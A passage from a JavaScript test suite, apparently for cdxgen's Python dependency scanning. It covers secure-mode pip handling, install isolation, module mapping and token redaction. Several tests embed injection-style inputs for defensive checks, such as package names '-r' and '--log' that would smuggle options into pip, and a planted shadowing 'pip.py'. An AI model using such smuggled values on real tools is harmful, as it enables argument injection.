      "base.txt": "-r requirements.txt\n-e .\n",
    });
    const file = join(projectDir, "requirements.txt");
    writeFileSync(file, "-r base.txt\nrequests==2.32.0\n");
    assert.ok(secureModePipBuildReason(file, projectDir));
  });
});

describe("getPipFrozenTree() in secure mode", () => {
  const run = async (files) => {
    const projectDir = createMockEnv(
      `secure_pip_tree_${Math.random().toString(36).slice(2)}`,
      files,
    );
    const commands = [];
    const { getPipFrozenTree: getPipFrozenTreeMocked } = await esmock(
      "./pythonutils.js",
      {
        "../core/activity.js": { isSecureMode: true },
        "../core/fs.js": {
          safeSpawnSync: (command, args) => {
            commands.push([command, ...args]);
            return { status: 0, stdout: "", stderr: "" };
          },
        },
      },
    );
    resetRunState();
    await getPipFrozenTreeMocked(
      projectDir,
      join(projectDir, Object.keys(files)[0]),
      join(baseTempDir, `secure_pip_venv_${commands.length}`),
      undefined,
      undefined,
      () => [],
    );
    return {
      installs: commands.filter((args) => args.includes("install")),
      warnings: getNotes()
        .filter((note) => note.code === "CDX1410")
        .map((note) => note.message),
    };
  };

  it("does not run pip for a requirements file that names the project directory", async () => {
    const { installs, warnings } = await run({
      "requirements.txt": "requests==2.32.0\n-e .\n",
    });
    assert.deepStrictEqual(installs, []);
    assert.ok(warnings.some((w) => w.includes("Secure mode")));
  });

  it("does not run pip to build a pyproject.toml project", async () => {
    const { installs, warnings } = await run({
      "pyproject.toml": '[project]\nname = "demo"\nversion = "1.0"\n',
    });
    assert.deepStrictEqual(installs, []);
    assert.ok(warnings.some((w) => w.includes("Secure mode")));
  });

  it("installs a requirements file of named packages with --only-binary", async () => {
    const { installs } = await run({
      "requirements.txt": "requests==2.32.0\n",
    });
    assert.strictEqual(installs.length, 1);
    assert.ok(installs[0].includes("--only-binary=:all:"));
    assert.ok(installs[0].includes("-r"));
  });
});

describe("getPipFrozenTree() build tools", () => {
  const TREE = ["pip", "setuptools", "wheel", "requests"].map((name) => ({
    name,
    version: "1.0",
    dependencies: [],
  }));
  const run = async (files) => {
    const projectDir = createMockEnv(
      `pip_tree_tools_${Math.random().toString(36).slice(2)}`,
      files,
    );
    const { getPipFrozenTree: getPipFrozenTreeMocked } = await esmock(
      "./pythonutils.js",
      {
        "../core/fs.js": {
          safeSpawnSync: () => ({ status: 0, stdout: "", stderr: "" }),
        },
      },
    );
    const retMap = await getPipFrozenTreeMocked(
      projectDir,
      join(projectDir, Object.keys(files)[0]),
      join(projectDir, "venv"),
      undefined,
      projectDir,
      () => structuredClone(TREE),
    );
    const names = (list) => list.map(({ name }) => name).sort();
    return {
      packages: names(retMap.pkgList),
      roots: names(retMap.rootList),
      tools: names(retMap.formulationList),
    };
  };

  it("keeps the tools of the environment out of the packages", async () => {
    for (const files of [
      { "requirements.txt": "requests==1.0\n" },
      { "setup.py": "setup(install_requires=['requests'])\n" },
      {
        "pyproject.toml":
          '[build-system]\nrequires = ["setuptools", "wheel"]\n[project]\nname = "x"\nversion = "1"\ndependencies = ["requests"]\n[project.optional-dependencies]\ndev = ["wheel"]\n',
      },
    ]) {
      assert.deepStrictEqual(await run(files), {
        packages: ["requests"],
        roots: ["requests"],
        tools: ["pip", "setuptools", "wheel"],
      });
    }
  });

  it("lists a tool the project declares as a dependency", async () => {
    for (const files of [
      {
        "requirements.txt": "-r base.txt\nrequests==1.0\n",
        "base.txt": "setuptools==1.0\n",
      },
      { "setup.py": "setup(install_requires=['requests', 'setuptools>=1'])\n" },
      {
        "setup.py": "setup()\n",
        "setup.cfg":
          "[options]\ninstall_requires =\n    requests\n    setuptools\n",
      },
      {
        "pyproject.toml":
          '[project]\nname = "x"\nversion = "1"\ndependencies = ["requests", "setuptools"]\n',
      },
    ]) {
      assert.deepStrictEqual(await run(files), {
        packages: ["requests", "setuptools"],
        roots: ["requests", "setuptools"],
        tools: ["pip", "wheel"],
      });
    }
  });
});

describe("getPipTreeForPackages()", () => {
  it("installs only named requirements, after the end of the options", async () => {
    const projectDir = createMockEnv("pip_tree_args", {
      "==1.0": "./payload\n",
    });
    const commands = [];
    const { getPipTreeForPackages: getPipTreeForPackagesMocked } = await esmock(
      "./pythonutils.js",
      {
        "../core/fs.js": {
          safeSpawnSync: (_command, args) => {
            commands.push(args);
            return { status: 0, stdout: "", stderr: "" };
          },
        },
      },
    );
    const retMap = getPipTreeForPackagesMocked(
      projectDir,
      [
        { name: "-r", version: "1.0" },
        { name: "--log", version: "out.log" },
        { name: "requests", version: "2.32.0" },
      ],
      join(baseTempDir, "pip_tree_args_venv"),
      undefined,
      () => [],
    );
    // The bootstrap of pip itself is the only other install.
    const installs = commands.filter(
      (args) => args.includes("install") && args.at(-1) !== "pip",
    );
    assert.deepStrictEqual(
      installs.map((args) => args.slice(-2)),
      [["--", "requests==2.32.0"]],
    );
    assert.deepStrictEqual(
      retMap.failedPkgList.map((apkg) => apkg.name),
      ["-r", "--log"],
    );
  });
});

describe("getPipTreeForPackages() working directory", () => {
  it("installs from an empty temporary directory, not the scanned tree", async () => {
    const projectDir = createMockEnv("pip_tree_cwd", {
      "pip.py": "raise SystemExit('shadowed')\n",
    });
    const calls = [];
    const { getPipTreeForPackages: getPipTreeForPackagesMocked } = await esmock(
      "./pythonutils.js",
      {
        "../core/fs.js": {
          safeSpawnSync: (_command, args, options) => {
            calls.push({
              args,
              cwd: options?.cwd,
              safePath: options?.env?.PYTHONSAFEPATH,
              shell: options?.shell,
            });
            return { status: 0, stdout: "", stderr: "" };
          },
        },
        // Windows is where the other python steps start through a shell.
        "../core/paths.js": { isWin: true },
      },
    );
    const originalArgs = process.env.PIP_INSTALL_ARGS;
    process.env.PIP_INSTALL_ARGS = "-c constraints.txt --find-links=wheels";
    try {
      getPipTreeForPackagesMocked(
        projectDir,
        [{ name: "requests", version: "2.32.0" }],
        join(baseTempDir, "pip_tree_cwd_venv"),
        undefined,
        () => [],
      );
    } finally {
      if (originalArgs === undefined) {
        delete process.env.PIP_INSTALL_ARGS;
      } else {
        process.env.PIP_INSTALL_ARGS = originalArgs;
      }
    }
    const install = calls.find(
      (call) => call.args.at(-1) === "requests==2.32.0",
    );
    assert.ok(install, "expected the requirement to be installed");
    assert.ok(install.cwd, "expected an explicit working directory");
    assert.notStrictEqual(resolve(install.cwd), resolve(projectDir));
    assert.strictEqual(install.safePath, "1");
    assert.ok(!install.shell, "the install runs without a shell");
    assert.ok(!existsSync(install.cwd), "the temporary directory is removed");
    assert.strictEqual(
      install.args[install.args.indexOf("-c") + 1],
      join(projectDir, "constraints.txt"),
    );
    assert.ok(
      install.args.includes(`--find-links=${join(projectDir, "wheels")}`),
    );
  });
});

describe("resolvePipArgPaths()", () => {
  it("resolves only relative path values of path options", () => {
    const base = join(baseTempDir, "pip_args_base");
    const absolute = resolve(baseTempDir, "abs", "c.txt");
    assert.deepStrictEqual(
      resolvePipArgPaths(
        [
          "--no-compile",
          "-c",
          "c.txt",
          "--constraint",
          absolute,
          "--find-links=https://example.com/wheels",
          "--target=out",
          "--python-version",
          "3.10",
        ],
        base,
      ),
      [
        "--no-compile",
        "-c",
        join(base, "c.txt"),
        "--constraint",
        absolute,
        "--find-links=https://example.com/wheels",
        `--target=${join(base, "out")}`,
        "--python-version",
        "3.10",
      ],
    );
  });
});

describe("getPyModules without Python sources", () => {
  it("runs atom parsedeps only when the tree holds Python sources", async () => {
    const projectDir = createMockEnv("parsedeps-node-only", {
      "package.json": JSON.stringify({ name: "web", version: "1.0.0" }),
      // node-gyp ships Python; a dependency's sources are not the project's
      [join("node_modules", "node-gyp", "gyp", "gyp_main.py")]: "import sys\n",
    });
    const logFile = join(baseTempDir, "parsedeps-argv.log");
    const stubPath = join(baseTempDir, "parsedeps-atom-stub.js");
    writeFileSync(
      stubPath,
      `require("node:fs").appendFileSync(${JSON.stringify(logFile)}, JSON.stringify(process.argv.slice(2)) + "\\n");\n`,
    );
    const atomRuns = () =>
      existsSync(logFile)
        ? readFileSync(logFile, "utf-8")
            .trim()
            .split("\n")
            .map((line) => JSON.parse(line))
        : [];
    const originalAtomCmd = process.env.ATOM_CMD;
    process.env.ATOM_CMD = `${process.execPath} ${stubPath}`;
    try {
      assert.strictEqual(hasPythonSources(projectDir, {}), false);
      const retMap = await getPyModules(projectDir, [], { deep: true });
      assert.deepStrictEqual(atomRuns(), []);
      assert.deepStrictEqual(retMap.pkgList, []);

      writeFileSync(join(projectDir, "app.py"), "import requests\n");
      assert.strictEqual(hasPythonSources(projectDir, {}), true);
      assert.strictEqual(
        hasPythonSources(projectDir, { exclude: ["**/app.py"] }),
        false,
      );
      await getPyModules(projectDir, [], { deep: true });
      const runs = atomRuns();
      assert.strictEqual(runs.length, 1);
      assert.ok(runs[0].includes("parsedeps"));
      assert.strictEqual(runs[0][runs[0].indexOf("-l") + 1], "python");
    } finally {
      if (originalAtomCmd === undefined) {
        delete process.env.ATOM_CMD;
      } else {
        process.env.ATOM_CMD = originalAtomCmd;
      }
    }
  });
});

describe("getPyModules with a repeated slices file", () => {
  it("lists a namespace package once however often it is imported", async () => {
    const files = { [join("assets", "loader.py")]: "" };
    for (let i = 0; i < 50; i++) {
      files[join("assets", `d${i}`)] = "";
    }
    const projectDir = createMockEnv("first_party_repeated", files);
    const names = Array.from({ length: 200 }, () => "assets");
    // Symbolic links need extra privileges on Windows.
    if (process.platform !== "win32") {
      for (let i = 0; i < 5; i++) {
        symlinkSync(
          join(projectDir, "assets"),
          join(projectDir, `alias${i}`),
          "dir",
        );
        names.push(`alias${i}`, `alias${i}`);
      }
    }
    const slicesFile = join(projectDir, "deps.slices.json");
    writeFileSync(
      slicesFile,
      JSON.stringify({ modules: names.map((name) => ({ name })) }),
    );
    const assetsDir = realpathSync(join(projectDir, "assets"));
    let listings = 0;
    const { getPyModules: getPyModulesCounted } = await esmock(
      "./pythonutils.js",
      {
        "node:fs": {
          readdirSync: (dir, ...rest) => {
            if (realpathSync(dir) === assetsDir) {
              listings++;
            }
            return readdirSync(dir, ...rest);
          },
        },
      },
    );
    const retMap = await getPyModulesCounted(projectDir, [], {
      depsSlicesFile: slicesFile,
    });
    assert.deepStrictEqual(retMap.pkgList, []);
    assert.strictEqual(listings, 1);
  });
});

describe("getPyModules for container and OS scans", () => {
  it("never runs atom parsedeps however deep the scan is", async () => {
    // An unpacked image layer layout: Python sources with no manifest
    const projectDir = createMockEnv("parsedeps-oci-dir", {
      [join("usr", "local", "lib", "python3.12", "site-packages", "app.py")]:
        "import requests\n",
    });
    assert.strictEqual(hasPythonSources(projectDir, {}), true);
    // findAppModules is the atom entry behind parsedeps, so counting its
    // calls needs no process and cannot race the other atom stubs of this
    // file over ATOM_CMD.
    let atomCalls = 0;
    const { getPyModules: getPyModulesGuarded } = await esmock(
      "./pythonutils.js",
      {
        "../inventory/atomUtils.js": {
          findAppModules: () => {
            atomCalls += 1;
            return [];
          },
        },
      },
    );
    for (const projectType of [["oci"], ["rootfs"], ["os"], ["windows"]]) {
      const retMap = await getPyModulesGuarded(projectDir, [], {
        deep: true,
        projectType,
      });
      assert.deepStrictEqual(retMap.pkgList, [], `${projectType}`);
      assert.deepStrictEqual(retMap.modList, [], `${projectType}`);
      assert.deepStrictEqual(retMap.dependenciesList, [], `${projectType}`);
    }
    assert.strictEqual(
      atomCalls,
      0,
      "atom must not run for a container or OS scan",
    );
    // The source scan of the same tree keeps its parsedeps leg
    await getPyModulesGuarded(projectDir, [], { deep: true });
    assert.strictEqual(atomCalls, 1);
  });
});

describe("getPipFrozenTree() evidence", () => {
  it("records an activated environment by name, not by its host path", async () => {
    // Environments of virtualenvwrapper, Poetry, pipenv and conda live under
    // the home directory of the user, away from the project.
    const isWindows = process.platform === "win32";
    const pipFile = join(
      isWindows ? "Scripts" : "bin",
      isWindows ? "pip.exe" : "pip",
    );
    const projectPath = createMockEnv(join("home", "alice", "src", "shop"));
    const venvPath = createMockEnv(
      join("home", "alice", ".virtualenvs", "shop-venv"),
      { "pyvenv.cfg": "version = 3.12.0\n", [pipFile]: "" },
    );
    const condaPath = createMockEnv(
      join("home", "alice", "miniconda3", "envs", "shop-conda"),
      { [join("conda-meta", "history")]: "", [pipFile]: "" },
    );
    const savedEnv = {
      VIRTUAL_ENV: process.env.VIRTUAL_ENV,
      CONDA_PREFIX: process.env.CONDA_PREFIX,
    };
    try {
      for (const [envVar, envPath, envName] of [
        ["VIRTUAL_ENV", venvPath, "shop-venv"],
        ["CONDA_PREFIX", condaPath, "shop-conda"],
      ]) {
        delete process.env.VIRTUAL_ENV;
        delete process.env.CONDA_PREFIX;
        process.env[envVar] = envPath;
        const { pkgList } = await getPipFrozenTree(
          projectPath,
          undefined,
          undefined,
          undefined,
          undefined,
          () => [{ name: "alpha", version: "1.0", dependencies: [] }],
        );
        assert.strictEqual(pkgList.length, 1);
        assert.strictEqual(pkgList[0].purl, "pkg:pypi/alpha@1.0");
        assert.deepStrictEqual(pkgList[0].evidence.identity.methods, [
          { technique: "instrumentation", confidence: 1, value: envName },
        ]);
      }
    } finally {
      for (const [name, value] of Object.entries(savedEnv)) {
        if (value === undefined) {
          delete process.env[name];
        } else {
          process.env[name] = value;
        }
      }
    }
  });
});

describe("mapInstalledPyModules (#5044)", () => {
  const sitePackages = isWinPlatform()
    ? join(".venv", "Lib", "site-packages")
    : join(".venv", "lib", "python3.12", "site-packages");

  it("maps the oqs module to liboqs-python from RECORD, with no top_level.txt", () => {
    // liboqs-python ships no top_level.txt; its RECORD lists oqs/__init__.py.
    // `oqs` on PyPI is a different project, so the module's own name must
    // never be taken for the distribution's.
    const distInfo = join(sitePackages, "liboqs_python-0.16.0.2.dist-info");
    const projectDir = createMockEnv("installed-oqs", {
      [join(distInfo, "METADATA")]:
        "Metadata-Version: 2.1\nName: liboqs-python\nVersion: 0.16.0.2\n",
      [join(distInfo, "RECORD")]:
        "oqs/__init__.py,sha256=abc,100\n" +
        "oqs/oqs.py,sha256=def,200\n" +
        "liboqs_python-0.16.0.2.dist-info/METADATA,,\n",
      [join(sitePackages, "typing_extensions-4.12.2.dist-info", "METADATA")]:
        "Name: typing_extensions\nVersion: 4.12.2\n",
      [join(
        sitePackages,
        "typing_extensions-4.12.2.dist-info",
        "top_level.txt",
      )]: "typing_extensions\n",
    });
    const mapping = mapInstalledPyModules([projectDir]);
    assert.strictEqual(mapping.get("oqs"), "liboqs-python");
    assert.strictEqual(mapping.get("typing_extensions"), "typing_extensions");
  });

  it("leaves a module two distributions provide unmapped", () => {
    const dist = (dir, name) => ({
      [join(sitePackages, dir, "METADATA")]: `Name: ${name}\nVersion: 1.0\n`,
      [join(sitePackages, dir, "RECORD")]: "sharedpkg/__init__.py,,\n",
    });
    const projectDir = createMockEnv("installed-ambiguous", {
      ...dist("alpha-1.0.dist-info", "alpha"),
      ...dist("beta-1.0.dist-info", "beta"),
    });
    assert.strictEqual(
      mapInstalledPyModules([projectDir]).has("sharedpkg"),
      false,
    );
  });

  it("does not treat two spellings of one distribution name as two providers", () => {
    const envA = createMockEnv("spelling-a", {
      [join(sitePackages, "te-4.dist-info", "METADATA")]:
        "Name: typing_extensions\nVersion: 4\n",
      [join(sitePackages, "te-4.dist-info", "top_level.txt")]:
        "typing_extensions\n",
    });
    const envB = createMockEnv("spelling-b", {
      [join(sitePackages, "te-4.dist-info", "METADATA")]:
        "Name: Typing-Extensions\nVersion: 4\n",
      [join(sitePackages, "te-4.dist-info", "top_level.txt")]:
        "typing_extensions\n",
    });
    assert.strictEqual(
      mapInstalledPyModules([envA, envB]).get("typing_extensions"),
      "typing_extensions",
    );
  });

  it("reads quoted RECORD rows whose path holds a comma", () => {
    const distInfo = join(sitePackages, "weird-1.0.dist-info");
    const projectDir = createMockEnv("installed-quoted-record", {
      [join(distInfo, "METADATA")]: "Name: weird\nVersion: 1.0\n",
      [join(distInfo, "RECORD")]:
        '"weirdmod/a,b.py",sha256=x,1\n"odd""mod/x.py",,\n',
    });
    const mapping = mapInstalledPyModules([projectDir]);
    assert.strictEqual(mapping.get("weirdmod"), "weird");
    assert.strictEqual(mapping.has('"weirdmod'), false);
    assert.strictEqual(mapping.has('odd"mod'), false);
  });

  it("stops reading after a bounded number of dist-info directories", () => {
    const projectDir = createMockEnv("installed-many", {});
    const site = join(projectDir, sitePackages);
    for (let i = 0; i < 4200; i++) {
      const distInfo = join(site, `d${i}-1.0.dist-info`);
      mkdirSync(distInfo, { recursive: true });
      writeFileSync(join(distInfo, "top_level.txt"), `mod${i}\n`);
    }
    const mapping = mapInstalledPyModules([projectDir]);
    assert.ok(mapping.size > 0);
    assert.ok(mapping.size <= 4096, `read ${mapping.size} distributions`);
  });
});

/**
 * Run getPyModules over a slices file with PyPI answered locally: each
 * request returns the requested name at version 1.0.
 */
async function getPyModulesOffline(projectDir, modules, installDirs) {
  const slicesFile = join(projectDir, "deps.slices.json");
  writeFileSync(slicesFile, JSON.stringify({ modules }));
  const previousPypiUrl = process.env.PYPI_URL;
  process.env.PYPI_URL = "http://127.0.0.1:1/pypi/";
  const agentGet = sinon.stub().callsFake(async (url) => ({
    statusCode: 200,
    body: {
      info: { name: url.split("/")[4], version: "1.0", classifiers: [] },
      releases: {},
      urls: [],
    },
  }));
  try {
    const { resetBatchFetchAvailability } = await import(
      "../inventory/fetchBatch.js"
    );
    resetBatchFetchAvailability();
    const { getPyModules: mockedGetPyModules } = await esmock(
      "./pythonutils.js",
      {},
      {
        "../core/httpClient.js": {
          createHttpClient: sinon.stub().returns({ get: agentGet }),
        },
      },
    );
    return await mockedGetPyModules(
      projectDir,
      [],
      { depsSlicesFile: slicesFile },
      installDirs,
    );
  } finally {
    if (previousPypiUrl === undefined) {
      delete process.env.PYPI_URL;
    } else {
      process.env.PYPI_URL = previousPypiUrl;
    }
  }
}

function withEnv(vars, fn) {
  const previous = {};
  for (const [name, value] of Object.entries(vars)) {
    previous[name] = process.env[name];
    if (value === undefined) {
      delete process.env[name];
    } else {
      process.env[name] = value;
    }
  }
  const restore = () => {
    for (const [name, value] of Object.entries(previous)) {
      if (value === undefined) {
        delete process.env[name];
      } else {
        process.env[name] = value;
      }
    }
  };
  return fn().finally(restore);
}

describe("getPyModules with installed distributions (#5044)", async () => {
  // Each test sets VIRTUAL_ENV, so they run one after another.
  const sitePackages = (root) =>
    isWinPlatform()
      ? join(root, "Lib", "site-packages")
      : join(root, "lib", "python3.12", "site-packages");

  await it("resolves import oqs to the installed liboqs-python, never pkg:pypi/oqs", async () => {
    const distInfo = join(
      sitePackages(".venv"),
      "liboqs_python-0.16.0.2.dist-info",
    );
    const projectDir = createMockEnv("parsedeps-oqs", {
      "app.py": "import oqs\n",
      [join(distInfo, "METADATA")]: "Name: liboqs-python\nVersion: 0.16.0.2\n",
      [join(distInfo, "RECORD")]: "oqs/__init__.py,,\n",
    });
    const retMap = await withEnv(
      { VIRTUAL_ENV: undefined, CONDA_PREFIX: undefined },
      () => getPyModulesOffline(projectDir, [{ name: "oqs" }]),
    );
    assert.deepStrictEqual(
      retMap.pkgList.map((p) => p.name),
      ["liboqs-python"],
    );
    // The module keeps its name, so the evidence step still finds `oqs`.
    assert.strictEqual(retMap.modList[0].name, "oqs");
    assert.strictEqual(retMap.modList[0].packageName, "liboqs-python");
  });

  await it("does not map a namespace import to the distribution owning its top-level package", async () => {
    // protobuf's top_level.txt says `google`; google.cloud.storage is another
    // distribution sharing that namespace.
    const distInfo = join(sitePackages(".venv"), "protobuf-5.0.dist-info");
    const projectDir = createMockEnv("parsedeps-namespace", {
      "app.py": "import google.cloud.storage\n",
      [join(distInfo, "METADATA")]: "Name: protobuf\nVersion: 5.0\n",
      [join(distInfo, "top_level.txt")]: "google\n",
    });
    const retMap = await withEnv(
      { VIRTUAL_ENV: undefined, CONDA_PREFIX: undefined },
      () => getPyModulesOffline(projectDir, [{ name: "google.cloud.storage" }]),
    );
    assert.strictEqual(
      retMap.pkgList.some((p) => p.name === "protobuf"),
      false,
    );
    assert.strictEqual(retMap.modList[0].packageName, undefined);
  });

  await it("ignores CONDA_PREFIX and a VIRTUAL_ENV outside the scanned tree", async () => {
    const outer = createMockEnv("outer-env", {
      [join(sitePackages(""), "unrelated-9.9.dist-info", "METADATA")]:
        "Name: unrelated-dist\nVersion: 9.9\n",
      [join(sitePackages(""), "unrelated-9.9.dist-info", "top_level.txt")]:
        "requests\n",
    });
    const projectDir = createMockEnv("parsedeps-outer-env", {
      "app.py": "import requests\n",
    });
    const retMap = await withEnv(
      { VIRTUAL_ENV: outer, CONDA_PREFIX: outer },
      () => getPyModulesOffline(projectDir, [{ name: "requests" }]),
    );
    assert.deepStrictEqual(
      retMap.pkgList.map((p) => p.name),
      ["requests"],
    );
    assert.strictEqual(retMap.modList[0].packageName, undefined);
  });

  await it("reads a VIRTUAL_ENV inside the scanned tree and cdxgen's own install directory", async () => {
    const projectDir = createMockEnv("parsedeps-inner-env", {
      "app.py": "import oqs\nimport yaml\n",
      [join(
        sitePackages("env-custom"),
        "liboqs_python-0.16.0.dist-info",
        "RECORD",
      )]: "oqs/__init__.py,,\n",
    });
    const toolDir = createMockEnv("cdxgen-venv-own", {
      [join(sitePackages(""), "PyYAML-6.0.2.dist-info", "METADATA")]:
        "Name: PyYAML\nVersion: 6.0.2\n",
      [join(sitePackages(""), "PyYAML-6.0.2.dist-info", "top_level.txt")]:
        "yaml\n",
    });
    const retMap = await withEnv(
      { VIRTUAL_ENV: join(projectDir, "env-custom"), CONDA_PREFIX: undefined },
      () =>
        getPyModulesOffline(
          projectDir,
          [{ name: "oqs" }, { name: "yaml" }],
          [toolDir],
        ),
    );
    // The dist-info directory name stands in for a missing METADATA.
    assert.deepStrictEqual(
      retMap.modList.map((m) => m.packageName),
      ["liboqs-python", "pyyaml"],
    );
  });
});

function isWinPlatform() {
  return process.platform === "win32";
}

describe("getPyModules with a default slices file outside the project", () => {
  it("does not reuse a stale deps.slices.json from the working directory", async () => {
    // A previous run's slices file in the directory cdxgen happens to run
    // from must not inject its modules into an unrelated project scanned
    // with the default --deps-slices-file name. Run in a subprocess so the
    // working directory change cannot leak into sibling tests.
    const { spawnSync } = await import("node:child_process");
    const projectDir = createMockEnv("parsedeps-unrelated", {
      "package.json": JSON.stringify({ name: "web", version: "1.0.0" }),
    });
    const staleDir = mkdtempSync(join(tmpdir(), "cdxgen-stale-slices-"));
    writeFileSync(
      join(staleDir, "deps.slices.json"),
      JSON.stringify({ modules: [{ name: "evilmod-poisoned" }] }),
    );
    const moduleUrl = new URL("./pythonutils.js", import.meta.url).href;
    try {
      const result = spawnSync(
        process.execPath,
        [
          "--input-type=module",
          "-e",
          `const { getPyModules } = await import(${JSON.stringify(moduleUrl)});
           const r = await getPyModules(${JSON.stringify(projectDir)}, [], {
             deep: true,
             depsSlicesFile: "deps.slices.json",
           });
           console.log(JSON.stringify({
             pkgList: r.pkgList.map((p) => p.name),
             modList: r.modList.map((m) => m.name),
           }));`,
        ],
        { cwd: staleDir, encoding: "utf-8", env: { ...process.env } },
      );
      assert.strictEqual(result.status, 0, result.stderr || result.stdout);
      const out = JSON.parse(result.stdout.trim().split("\n").pop());
      assert.deepStrictEqual(out.pkgList, []);
      assert.deepStrictEqual(out.modList, []);
    } finally {
      rmSync(staleDir, { recursive: true, force: true });
    }
  });

  it("does not reuse it when only the usages slices file was named", async () => {
    // The default deps slices file wins over the usages one, so naming the
    // usages file must not vouch for a stale deps.slices.json.
    const { spawnSync } = await import("node:child_process");
    const projectDir = createMockEnv("parsedeps-unrelated-usages", {
      "readme.txt": "no python here\n",
    });
    const staleDir = mkdtempSync(join(tmpdir(), "cdxgen-stale-slices-"));
    writeFileSync(
      join(staleDir, "deps.slices.json"),
      JSON.stringify({ modules: [{ name: "stalepkg", version: "9.9.9" }] }),
    );
    const moduleUrl = new URL("./pythonutils.js", import.meta.url).href;
    try {
      const result = spawnSync(
        process.execPath,
        [
          "--input-type=module",
          "-e",
          `const { getPyModules } = await import(${JSON.stringify(moduleUrl)});
           const r = await getPyModules(${JSON.stringify(projectDir)}, [], {
             depsSlicesFile: "deps.slices.json",
             usagesSlicesFile: ${JSON.stringify(join(staleDir, "nonexistent", "usages.slices.json"))},
           });
           console.log(JSON.stringify(r.modList.map((m) => m.name)));`,
        ],
        { cwd: staleDir, encoding: "utf-8", env: { ...process.env } },
      );
      assert.strictEqual(result.status, 0, result.stderr || result.stdout);
      assert.deepStrictEqual(
        JSON.parse(result.stdout.trim().split("\n").pop()),
        [],
      );
    } finally {
      rmSync(staleDir, { recursive: true, force: true });
    }
  });
});

describe("getPyModules with setup.py requirements", () => {
  it("keeps the distribution name of a parsedeps module and nothing else", async () => {
    const token = "5d1c9e07b3a84f62c0de";
    const projectDir = createMockEnv("parsedeps-direct-references", {});
    const slicesFile = join(projectDir, "deps.slices.json");
    // What atom parsedeps reports for the install_requires entries of a
    // setup.py: the requirement as written, split at a version operator only.
    const mod = (name, version = "", versionSpecifiers = "") => ({
      name,
      version,
      versionSpecifiers,
      importedSymbols: "",
    });
    writeFileSync(
      slicesFile,
      JSON.stringify({
        modules: [
          mod("plaindep", "", ">=2.0,<3"),
          mod("pinned", `1.2.3 # https://u:${token}@h/`),
          // atom moves the `==` clause into the version
          mod("werkzeug", "3.0.3", "!=3.0.0"),
          mod("wild", "1.*"),
          // atom 4.0.9 leaves a pin in the specifiers when it is `===` or a
          // marker follows it, and atom 4.0.8 leaves a parenthesised set in
          // the name
          mod("arb", "", "===1.0"),
          mod("mkr", "", "==1.0; python_version<'3.12'"),
          mod("tri", "", "===1.0,!=0.9"),
          // atom 4.0.8 takes `==` out of a `===` clause: version `=1.0`
          mod("arb8", "=1.0"),
          mod("y", "=1.0; python_version<'3.12'"),
          mod("p3", "=1.0.post1", ">=0.1"),
          // atom 4.0.8 keeps the white space after the operator
          mod("sp1", "= 1.0"),
          mod("sp4", "= 1.0; python_version<'3.12'"),
          mod("sp8", "= 1.0", " !=0.5"),
          // a wildcard after === is text, and pins nothing
          mod("o1", "=1.*"),
          mod("o4", "=1.0.*; python_version<'3.12'"),
          // atom 4.0.9 leaves the clause in the specifiers
          mod("sp9", "", "=== 1.0, !=0.5"),
          mod("paren (==1.0)"),
          mod("paren2 (>=1.0,==1.5)"),
          mod("paren3", "1.0"),
          mod("marked", "", ">=1.0; python_version < '3.8'"),
          mod("commented", "", `>=1.0 # https://u:${token}@h/`),
          mod("late", "", `>= 1.0 @ https://u:${token}@h/`),
          mod("extras[security,socks]>=2.0"),
          mod(`acme-sdk @ https://ci-bot:${token}@wheels.acme.example/a.whl`),
          mod(`acme-core @ http://ci-bot:${token}@wheels.acme.internal/a.whl`),
          mod(`nospace@https://ci-bot:${token}@wheels.acme.example/a.whl`),
          mod(`signed[extra] @ https://wheels.acme.example/a.whl?sig=${token}`),
          mod(`gitdep @ git+ssh://git:${token}@git.acme.example/gitdep.git`),
          mod(`mk @ http://ci:${token}@h.example/mk.whl ; os_name == 'nt'`),
          // Imported by the sources and required by URL
          { ...mod("both_ways"), importedSymbols: "both_ways.client" },
          mod(`both-ways @ http://ci-bot:${token}@wheels.acme.internal/b.whl`),
          mod(`git+http://oauth2:${token}@git.acme.example/egg.git#egg=egg`),
          mod(`http://ci-bot:${token}@wheels.acme.example/bare-1.0.whl`),
          mod(`-e git+ssh://git:${token}@git.acme.example/editable.git`),
        ],
      }),
    );
    const previousPypiUrl = process.env.PYPI_URL;
    const previousRsDisable = process.env.CDXGEN_RS_DISABLE;
    process.env.PYPI_URL = "http://127.0.0.1:1/pypi/";
    process.env.CDXGEN_RS_DISABLE = "fetch";
    const requested = [];
    const agentGet = sinon.stub().callsFake(async (url) => {
      requested.push(url);
      return {
        statusCode: 200,
        body: {
          info: { name: url.split("/")[4], version: "9.9.9", classifiers: [] },
          releases: {},
          urls: [],
        },
      };
    });
    try {
      const { resetBatchFetchAvailability } = await import(
        "../inventory/fetchBatch.js"
      );
      resetBatchFetchAvailability();
      const { getPyModules: mockedGetPyModules } = await esmock(
        "./pythonutils.js",
        {},
        {
          "../core/httpClient.js": {
            createHttpClient: sinon.stub().returns({ get: agentGet }),
          },
        },
      );
      const retMap = await mockedGetPyModules(projectDir, [], {
        depsSlicesFile: slicesFile,
      });
      assert.strictEqual(JSON.stringify(retMap).includes(token), false);
      assert.strictEqual(requested.join("\n").includes(token), false);
      // A direct reference is not looked up; an entry without a name is gone.
      assert.deepStrictEqual(requested.sort(), [
        "http://127.0.0.1:1/pypi/arb/1.0/json",
        "http://127.0.0.1:1/pypi/arb8/1.0/json",
        "http://127.0.0.1:1/pypi/commented/json",
        "http://127.0.0.1:1/pypi/extras/json",
        "http://127.0.0.1:1/pypi/late/json",
        "http://127.0.0.1:1/pypi/marked/json",
        "http://127.0.0.1:1/pypi/mkr/1.0/json",
        "http://127.0.0.1:1/pypi/o1/json",
        "http://127.0.0.1:1/pypi/o4/json",
        "http://127.0.0.1:1/pypi/p3/1.0.post1/json",
        "http://127.0.0.1:1/pypi/paren/1.0/json",
        "http://127.0.0.1:1/pypi/paren2/1.5/json",
        "http://127.0.0.1:1/pypi/paren3/1.0/json",
        "http://127.0.0.1:1/pypi/pinned/1.2.3/json",
        "http://127.0.0.1:1/pypi/plaindep/json",
        "http://127.0.0.1:1/pypi/sp1/1.0/json",
        "http://127.0.0.1:1/pypi/sp4/1.0/json",
        "http://127.0.0.1:1/pypi/sp8/1.0/json",
        "http://127.0.0.1:1/pypi/sp9/1.0/json",
        "http://127.0.0.1:1/pypi/tri/1.0/json",
        "http://127.0.0.1:1/pypi/werkzeug/3.0.3/json",
        "http://127.0.0.1:1/pypi/wild/json",
        "http://127.0.0.1:1/pypi/y/1.0/json",
      ]);
      const prop = (p, name) =>
        p.properties.find((aprop) => aprop.name === name)?.value;
      const summary = retMap.pkgList.map((p) => [
        p.name,
        p.version,
